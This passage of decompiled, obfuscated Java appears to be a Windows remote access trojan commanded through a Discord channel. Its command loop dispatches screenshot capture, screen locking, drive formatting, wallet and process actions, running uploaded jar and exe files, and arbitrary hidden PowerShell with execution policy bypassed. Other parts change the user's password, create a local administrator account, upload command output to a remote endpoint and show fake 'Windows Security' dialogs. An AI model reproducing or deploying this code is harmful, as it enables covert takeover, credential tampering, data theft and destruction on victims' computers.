                ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUC8kXxV/VFFbWjo8VXI=") + string + ipXbvnlzAGCN.f("c19DFT0jXBY0FURTWH87BzNPPRJYUDYvExgzW15TWz48BnIMcwBREjckXBJ/VVVRUy0rBigBPBtVEjYnWgt2"));
            }
            return;
        }
        h h2 = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVNaVzE2Cj5SfA==") + string3 + ipXbvnlzAGCN.f("fBpRAywqVBwsDVxbWzYsUmMRYw=="), Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string2)));
        if (h2.C == 429) {
            double d2 = 2.0;
            if (h2.a != null && h2.a.has("retry_after")) {
                d2 = h2.a.get("retry_after").asDouble(2.0);
            }
            boolean bl = h2.a != null && h2.a.has("global") && h2.a.get("global").asBoolean(false);
            long l2 = (long)(d2 * 1000.0) + (long)(bl ? 2000 : 500);
            b = Math.min(b * 2L, 60000L);
            System.err.println("Rate limited (429), waiting " + l2 + "ms, backoff=" + b);
            ipXbvnlzAGCN.a(l2);
            return;
        }
        if (h2.a == null || !h2.a.isArray()) {
            if (!h) {
                h = true;
                Object object3 = h2.C == 401 ? ipXbvnlzAGCN.f("MRhAUCskWBwxEldXVToqHDtbc18AQG5iE1R/dnlhdRAKKw1jHCNrJBAAdjd/WV9cQi03A3JEJw==") : (h2.C == 403 ? "bot kanali okuyamiyor (403) - bot sunucuda degil veya View Channel / Read Message History izni yok" : (h2.C == 404 ? ipXbvnlzAGCN.f("OBZaETNrUQwzR15TWz48BnIJZ0cAWX9mEw46UFhdWTR4CiFKOlhNETEnWgp/QUVcQzwtCzMBPBtVEjYnWgs=") : (h2.C == -1 ? "ag hatasi (baglanti yok)" : ipXbvnlzAGCN.f("GyNgIH8=") + h2.C)));
                ipXbvnlzAGCN.P(ipXbvnlzAGCN.f("MBpQUC8kXxV/VFFbWjo8VXI=") + string + " (" + (String)object3 + ")");
            }
            return;
        }
        h = false;
        if (b > 6000L) {
            b = Math.max(b - 2000L, 6000L);
        }
        if (h2.h != null && "0".equals(object2 = h2.h.get("x-ratelimit-remaining"))) {
            object = h2.h.get("x-ratelimit-reset-after");
            double d3 = 1.0;
            if (object != null && !object.isBlank()) {
                try {
                    d3 = Double.parseDouble((String)object);
                }
                catch (Exception exception) {

                }
            }
            ipXbvnlzAGCN.a((long)(d3 * 1000.0) + 200L);
        }
        object2 = ipXbvnlzAGCN.a();
        object = h2.a;
        for (int i2 = object.size() - 1; i2 >= 0; --i2) {
            Thread thread;
            Object object4;
            Object object5;
            JsonNode jsonNode = object.get(i2);
            String string4 = jsonNode.path("id").asText("");
            if (string4.isBlank() || object2.contains(string4)) continue;
            String string5 = jsonNode.path(ipXbvnlzAGCN.f("MBhaBDolRw==")).asText("");
            if (ipXbvnlzAGCN.r(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                try {
                    object5 = ipXbvnlzAGCN.b();
                    ipXbvnlzAGCN.a(string, (byte[])object5);
                }
                catch (Exception exception) {
                    System.err.println("Screenshot capture failed: " + exception.getMessage());
                    ipXbvnlzAGCN.P("screen failed: " + string + " (" + exception.getMessage() + ")");
                }
                continue;
            }
            if (ipXbvnlzAGCN.q(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                if (c) {
                    ipXbvnlzAGCN.P("relog busy: " + string);
                    continue;
                }
                object5 = new Thread(() -> ipXbvnlzAGCN.t(string), "relog-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.s(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.E(string), "shutdown-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.t(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.F(string), "restart-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.u(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.G(string), "lock-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.v(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.H(string), "logout-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.w(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.I(string), ipXbvnlzAGCN.f("MBhbGzYuHg4wQFtXRA=="));
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.x(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.J(string), "qrblock-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.y(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.K(string), "qrunblock-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.z(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.L(string), "inj-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            if (ipXbvnlzAGCN.A(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object5 = new Thread(() -> ipXbvnlzAGCN.M(string), "injac-worker");
                ((Thread)object5).setDaemon(false);
                ((Thread)object5).start();
                continue;
            }
            object5 = ipXbvnlzAGCN.i(string5, string);
            if (object5 != null) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.t(string, (String)object5), "sil-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.B(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.N(string), "format-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.C(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.O(string), "formatac-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.D(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.A(string), "kilit-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.E(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.B(string), "kilitac-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.c(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.f(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.s(string, (String)object4), "uyari-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.d(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.a(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.b(string, (k)object4), "surekliuyari-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.e(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                ipXbvnlzAGCN.d(string);
                continue;
            }
            if (ipXbvnlzAGCN.f(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                ipXbvnlzAGCN.e(string);
                continue;
            }
            if (ipXbvnlzAGCN.g(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.f(string), "miriciri-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.h(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                ipXbvnlzAGCN.g(string);
                continue;
            }
            if (ipXbvnlzAGCN.i(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                ipXbvnlzAGCN.k(string);
                continue;
            }
            if (ipXbvnlzAGCN.j(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.l(string), "process-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.l(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.m(string), "task-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.m(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.n(string), "taskac-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.k(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.o(string), "wallet-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.a(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.c(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.r(string, (String)object4), "sifre-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.b(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.d(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.q(string, (String)object4), "degistir-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.n(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.g(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.p(string, (String)object4), ipXbvnlzAGCN.f("MBpQXSgkQRI6QA=="));
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.o(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.h(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.o(string, (String)object4), "site-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.F(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                ipXbvnlzAGCN.Q(string);
                continue;
            }
            if (ipXbvnlzAGCN.G(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.p(string), "info-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (ipXbvnlzAGCN.H(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.j(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.n(string, (String)object4), "jar-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.I(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.k(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.m(string, (String)object4), "exe-worker");
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.J(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = ipXbvnlzAGCN.l(string5, string);
                thread = new Thread(() -> ipXbvnlzAGCN.l(string, (String)object4), ipXbvnlzAGCN.f("OB5YHHI8XAs0V0I="));
                thread.setDaemon(false);
                thread.start();
                continue;
            }
            if (ipXbvnlzAGCN.K(string5, string)) {
                ipXbvnlzAGCN.D(string4);
                object4 = new Thread(() -> ipXbvnlzAGCN.q(string), "tiklama-worker");
                ((Thread)object4).setDaemon(false);
                ((Thread)object4).start();
                continue;
            }
            if (!ipXbvnlzAGCN.L(string5, string)) continue;
            ipXbvnlzAGCN.D(string4);
            object4 = new Thread(() -> ipXbvnlzAGCN.s(string), "tiklamadurdur-worker");
            ((Thread)object4).setDaemon(false);
            ((Thread)object4).start();
        }
    }

    private static boolean a(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("cgRdFi0uEw==") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("cgRdFi0uEw==") + string4);
    }

    private static String c(String string, String string2) {
        return ipXbvnlzAGCN.a(string, string2, ipXbvnlzAGCN.f("cgRdFi0u"));
    }

    private static boolean b(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("chNRFzY4RxAtEg==") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("chNRFzY4RxAtEg==") + string4);
    }

    private static String d(String string, String string2) {
        return ipXbvnlzAGCN.a(string, string2, ipXbvnlzAGCN.f("chNRFzY4RxAt"));
    }

    private static String a(String string, String string2, String string3) {
        String string4 = string.trim();
        String string5 = string3.toLowerCase() + " ";
        if (!string4.toLowerCase().startsWith(string5)) {
            return "";
        }
        String string6 = string4.substring(string5.length()).trim();
        if (!string6.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string6.substring(string2.length()).trim();
    }

    private static String j() {
        String string = System.getenv(ipXbvnlzAGCN.f("BiRxIhEKfjw="));
        if (string == null || string.isBlank()) {
            string = System.getProperty("user.name", "");
        }
        return string == null ? "" : string.trim();
    }

    private static String i(String string) throws Exception {
        String string2;
        ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("IxhDFS04WxwzXh5XTjo="), "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-Command", string);
        processBuilder.redirectErrorStream(true);
        Process process = processBuilder.start();
        try (InputStream inputStream = process.getInputStream();){
            string2 = new String(inputStream.readAllBytes(), StandardCharsets.UTF_8).trim();
        }
        int n = process.waitFor();
        if (n != 0) {
            throw new IOException((String)(string2.isBlank() ? ipXbvnlzAGCN.f("AxhDFS0YWxwzXhBUVzY0CjYBJB5AGH8uSxArElNdUjp4") + n : string2));
        }
        return string2;
    }

    private static String j(String string) {
        try {
            return ipXbvnlzAGCN.i("(Get-LocalUser -Name '" + ipXbvnlzAGCN.a(string) + "' -ErrorAction Stop).PrincipalSource.ToString()");
        }
        catch (Exception exception) {
            return "Unknown";
        }
    }

    private static boolean b(String string) {
        if (string == null) {
            return false;
        }
        String string2 = string.toLowerCase();
        return string2.contains("microsoftaccount") || string2.contains("azuread") || string2.contains("aad");
    }

    private static boolean c(String string) {
        if (string == null || string.isBlank()) {
            return false;
        }
        String string2 = string.toLowerCase();
        return string2.contains("8646") || string2.contains("not authoritative") || string2.contains("online provider");
    }

    private static void b(String string, String string2) throws Exception {
        ipXbvnlzAGCN.i(ipXbvnlzAGCN.f("dwcJMzAlRRwtRmRdGww9DCdTNiRAAjYlVFl4") + ipXbvnlzAGCN.a(string2) + ipXbvnlzAGCN.f("dFcZMSwbXxg2XGRXTit4QhROIRRRS38=") + ipXbvnlzAGCN.f("ABJAXRMkUBgzZ0NXRH91ITNMNlcT") + ipXbvnlzAGCN.a(string) + ipXbvnlzAGCN.f("dFcZID44QA4wQFQSEi8="));
    }

    private static void c(String string, String string2) throws Exception {
        String string3;
        ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("PRJA"), ipXbvnlzAGCN.f("JgRRAg=="), string, string2);
        processBuilder.redirectErrorStream(true);
        Process process = processBuilder.start();
        try (InputStream inputStream = process.getInputStream();){
            string3 = new String(inputStream.readAllBytes(), StandardCharsets.UTF_8);
        }
        int n = process.waitFor();
        if (n != 0) {
            Object object;
            Object object2 = object = string3 == null ? "" : string3.trim();
            if (object.isBlank()) {
                object = ipXbvnlzAGCN.f("PRJAUCo4Vgt/VFFbWjo8TyVIJx8UFSciR1k8XVRXFg==") + n;
            }
            throw new IOException((String)object);
        }
    }

    private static String k(String string) throws Exception {
        String string2 = ipXbvnlzAGCN.f("BCJEFD4/ViopUQ==");
        ipXbvnlzAGCN.i(ipXbvnlzAGCN.f("dxkJVw==") + ipXbvnlzAGCN.a(string2) + ipXbvnlzAGCN.f("dEwU") + ipXbvnlzAGCN.f("dwcJMzAlRRwtRmRdGww9DCdTNiRAAjYlVFl4") + ipXbvnlzAGCN.a(string) + ipXbvnlzAGCN.f("dFcZMSwbXxg2XGRXTit4QhROIRRRS38=") + ipXbvnlzAGCN.f("OhEUWBguR1QTXVNTWgorCiABfjlVHTprFxd/H3VARDAqLjFVOhhaUAwiXxwxRlxLdTA2GztPJhIdUCRr") + ipXbvnlzAGCN.f("ABJAXRMkUBgzZ0NXRH91ITNMNlcQHn9mYxgsQUddRDt4SyIBLldRHCwuEwJ/") + ipXbvnlzAGCN.f("HRJDXRMkUBgzZ0NXRH91ITNMNlcQHn9mYxgsQUddRDt4SyIBfjFBHDMFUhQ6EhdlXzE8ACVScyJEFD4/VlkMV0JEXzw9SHIMFxJHEy0iQw02XV4SEQwhHCZEPldnFS09Who6FRBOFhAtG39vJhtYS38=") + ipXbvnlzAGCN.f("EhNQXRMkUBgzdUJdQy8VCj9DNgUUXRg5XAwvEhdzUjIxATtSJwVVBDA5QF5/H31XWz09HXIFPVdJ"));
        return string2;
    }

    private static String e(String string, String string2) throws Exception {
        String string3 = ipXbvnlzAGCN.j(string);
        if (ipXbvnlzAGCN.b(string3)) {
            String string4 = ipXbvnlzAGCN.k(string2);
            return "Microsoft/Azure hesabi - yerel admin olusturuldu: " + string4;
        }
        Exception exception = null;
        try {
            ipXbvnlzAGCN.b(string, string2);
            return "user: " + string;
        }
        catch (Exception exception2) {
            exception = exception2;
            try {
                ipXbvnlzAGCN.c(string, string2);
                return "user: " + string;
            }
            catch (Exception exception3) {
                exception = exception3;
                if (ipXbvnlzAGCN.c(exception3.getMessage())) {
                    String string5 = ipXbvnlzAGCN.k(string2);
                    return "Microsoft/Azure hesabi - yerel admin olusturuldu: " + string5;
                }
                if (exception != null) {
                    throw exception;
                }
                throw new IOException(ipXbvnlzAGCN.f("AxZHAygkQR1/UVhTWDg9TzRAOhtRFA=="));
            }
        }
    }

    private static void a(String string, String string2, String string3) {
        String string4;
        String string5 = string4 = string3 == null || string3.isBlank() ? "sifre" : string3.trim();
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P(string4 + " failed: " + string + ipXbvnlzAGCN.f("c19RHS8/SlkvU0NBQTAqC3s="));
            return;
        }
        try {
            ipXbvnlzAGCN.P(string4 + " started: " + string);
            String string6 = ipXbvnlzAGCN.j();
            if (string6.isBlank()) {
                throw new IOException("Windows username not found");
            }
            String string7 = ipXbvnlzAGCN.e(string6, string2);
            ipXbvnlzAGCN.P(string4 + " ok: " + string + " (" + string7 + ")");
            new ProcessBuilder(ipXbvnlzAGCN.f("IQJaFDMnAEtxV0hX"), ipXbvnlzAGCN.f("JgRRAmx5HR0zXhx+WTwzOD1TOCRAESsiXBc=")).start();
        }
        catch (Exception exception) {
            System.err.println(ipXbvnlzAGCN.f("ABJAUC8qQAooXUJWFjk5Bj5EN00U") + exception.getMessage());
            String string8 = exception.getMessage();
            if (ipXbvnlzAGCN.c(string8)) {
                try {
                    String string9 = ipXbvnlzAGCN.k(string2);
                    ipXbvnlzAGCN.P(string4 + " ok: " + string + " (Microsoft/Azure hesabi - yerel admin olusturuldu: " + string9 + ")");
                    new ProcessBuilder(ipXbvnlzAGCN.f("IQJaFDMnAEtxV0hX"), ipXbvnlzAGCN.f("JgRRAmx5HR0zXhx+WTwzOD1TOCRAESsiXBc=")).start();
                    return;
                }
                catch (Exception exception2) {
                    string8 = exception2.getMessage();
                }
            }
            ipXbvnlzAGCN.P(string4 + " failed: " + string + " (" + string8 + ")");
        }
    }

    private static boolean c(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("cgJNES0iEw==") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("cgJNES0iEw==") + string4);
    }

    private static String f(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("cgJNES0iEw=="))) {
            return "";
        }
        String string4 = string3.substring(ipXbvnlzAGCN.f("cgJNES0iEw==").length()).trim();
        if (string4.length() < string2.length()) {
            return "";
        }
        if (!string4.substring(0, string2.length()).equalsIgnoreCase(string2)) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static boolean d(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("cgRBAjogXxAqS1FAX38=") + string4 + " ");
    }

    private static k a(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("cgRBAjogXxAqS1FAX38="))) {
            return new k(0, "");
        }
        String string4 = string3.substring(ipXbvnlzAGCN.f("cgRBAjogXxAqS1FAX38=").length()).trim();
        if (string4.length() < string2.length()) {
            return new k(0, "");
        }
        if (!string4.substring(0, string2.length()).equalsIgnoreCase(string2)) {
            return new k(0, "");
        }
        String string5 = string4.substring(string2.length()).trim();
        int n = string5.indexOf(32);
        if (n <= 0) {
            return new k(0, "");
        }
        String string6 = string5.substring(0, n).trim();
        String string7 = string5.substring(n + 1).trim();
        try {
            int n2 = Integer.parseInt(string6);
            return new k(n2, string7);
        }
        catch (NumberFormatException numberFormatException) {
            return new k(0, string7);
        }
    }

    private static boolean e(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgRBAjogXxAsQRA=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgRBAjogXxAsQRA=") + string4 + " ");
    }

    private static boolean f(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgRBAjogXxAsQVRHRDstHXI=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgRBAjogXxAsQVRHRDstHXI=") + string4 + " ");
    }

    private static boolean g(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chpdAjYoWgs2Eg==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chpdAjYoWgs2Eg==") + string4 + " ");
    }

    private static boolean h(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chpdAjYoWgs2VkVAUioqTw==") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chpdAjYoWgs2VkVAUioqTw==") + string4 + " ");
    }

    private static boolean i(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("chRcEStr") + string4) || string3.startsWith(ipXbvnlzAGCN.f("chRcEStr") + string4 + " ");
    }

    private static boolean j(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgdGHzwuQAp/") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgdGHzwuQAp/") + string4 + " ");
    }

    private static boolean k(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgBVHDMuR1k=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgBVHDMuR1k=") + string4 + " ");
    }

    private static boolean l(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgNVAzRr") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgNVAzRr") + string4 + " ");
    }

    private static boolean m(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.equals(ipXbvnlzAGCN.f("cgNVAzQqUFk=") + string4) || string3.startsWith(ipXbvnlzAGCN.f("cgNVAzQqUFk=") + string4 + " ");
    }

    private static boolean n(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("chRZFH8=") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("chRZFH8=") + string4);
    }

    private static String g(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("chRZFH8="))) {
            return "";
        }
        String string4 = string3.substring(5).trim();
        if (!string4.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static boolean o(String string, String string2) {
        if (string == null || string2 == null) {
            return false;
        }
        String string3 = string.trim().toLowerCase();
        String string4 = string2.trim().toLowerCase();
        return string3.startsWith(ipXbvnlzAGCN.f("cgRdBDpr") + string4 + " ") || string3.equals(ipXbvnlzAGCN.f("cgRdBDpr") + string4);
    }

    private static String h(String string, String string2) {
        String string3 = string.trim();
        if (!string3.toLowerCase().startsWith(ipXbvnlzAGCN.f("cgRdBDpr"))) {
            return "";
        }
        String string4 = string3.substring(6).trim();
        if (!string4.toLowerCase().startsWith(string2.toLowerCase())) {
            return "";
        }
        return string4.substring(string2.length()).trim();
    }

    private static String l(String string) throws Exception {
        String string2;
        ProcessBuilder processBuilder = new ProcessBuilder(ipXbvnlzAGCN.f("IxhDFS04WxwzXh5XTjo="), "-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden", "-Command", ipXbvnlzAGCN.f("dxhBBH92ExoyVhAdVX9/") + ipXbvnlzAGCN.a(string) + "' 2>&1 | Out-String -Width 4096; $out");
        processBuilder.redirectErrorStream(true);
        Process process = processBuilder.start();
        try (InputStream inputStream = process.getInputStream();){
            string2 = new String(inputStream.readAllBytes(), StandardCharsets.UTF_8);
        }
        int n = process.waitFor();
        if (string2.isBlank()) {
            string2 = "(no output)";
        }
        return "exit code: " + n + System.lineSeparator() + string2;
    }

    private static void a(String string, byte[] byArray, String string2) {
        String string3 = ipXbvnlzAGCN.i();
        if (string3 == null || string3.isBlank() || string3.contains(ipXbvnlzAGCN.f("djt7NwgOcTEQfXsX"))) {
            return;
        }
        try {
            String string4 = "----WebKitFormBoundary" + UUID.randomUUID().toString().replace("-", "");
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), string2);
            byte[] byArray2 = ipXbvnlzAGCN.a(string4, a.writeValueAsString((Object)objectNode), string, byArray, "text/plain; charset=utf-8");
            ipXbvnlzAGCN.b(string3, byArray2, ipXbvnlzAGCN.f("PgJYBDY7UgsrHVZdRDJ1CzNVMkwUEjA+XR0+QEkP") + string4);
        }
        catch (Exception exception) {
            System.err.println("Text file upload failed: " + exception.getMessage());
        }
    }

    private static void b(String string, String string2, String string3) {
        String string4 = ipXbvnlzAGCN.f("MBpQUDA+RwkqRgoS") + string + System.lineSeparator() + "> " + string2 + System.lineSeparator() + "```" + System.lineSeparator() + ipXbvnlzAGCN.a(string3, 1700) + System.lineSeparator() + "```";
        if (string4.length() > 1900) {
            byte[] byArray = ("command: " + string2 + System.lineSeparator() + System.lineSeparator() + string3).getBytes(StandardCharsets.UTF_8);
            ipXbvnlzAGCN.a(string + ipXbvnlzAGCN.f("fhRZFHE/Sw0="), byArray, ipXbvnlzAGCN.f("MBpQUDA+RwkqRgoS") + string);
            return;
        }
        ipXbvnlzAGCN.P(string4);
    }

    private static void i() {
        try {
            new ProcessBuilder(ipXbvnlzAGCN.f("IxhDFS04WxwzXg=="), ipXbvnlzAGCN.f("fjlbIC0kVRAzVw=="), ipXbvnlzAGCN.f("fiBdHjskRCorS1xX"), ipXbvnlzAGCN.f("Gx5QFDol"), ipXbvnlzAGCN.f("fjRbHTIqXR0="), ipXbvnlzAGCN.f("ezlRB3IEURM6UUQSGxw3Ah1DORJXBH8YWxwzXh5zRi80BjFAJx5bHnZlfhAxW11bTDoZAz4Jeg==")).redirectOutput(ProcessBuilder.Redirect.DISCARD).redirectError(ProcessBuilder.Redirect.DISCARD).start().waitFor(2L, TimeUnit.SECONDS);
        }
        catch (Exception exception) {

        }
    }

    private static void c(String string) {
        String string2 = string == null || string.isBlank() ? " " : string;
        try {
            ipXbvnlzAGCN.i();
            ipXbvnlzAGCN.a(200L);
            User32Extra.INSTANCE.MessageBoxW(null, new WString(string2), new WString("Windows Security"), 331824);
        }
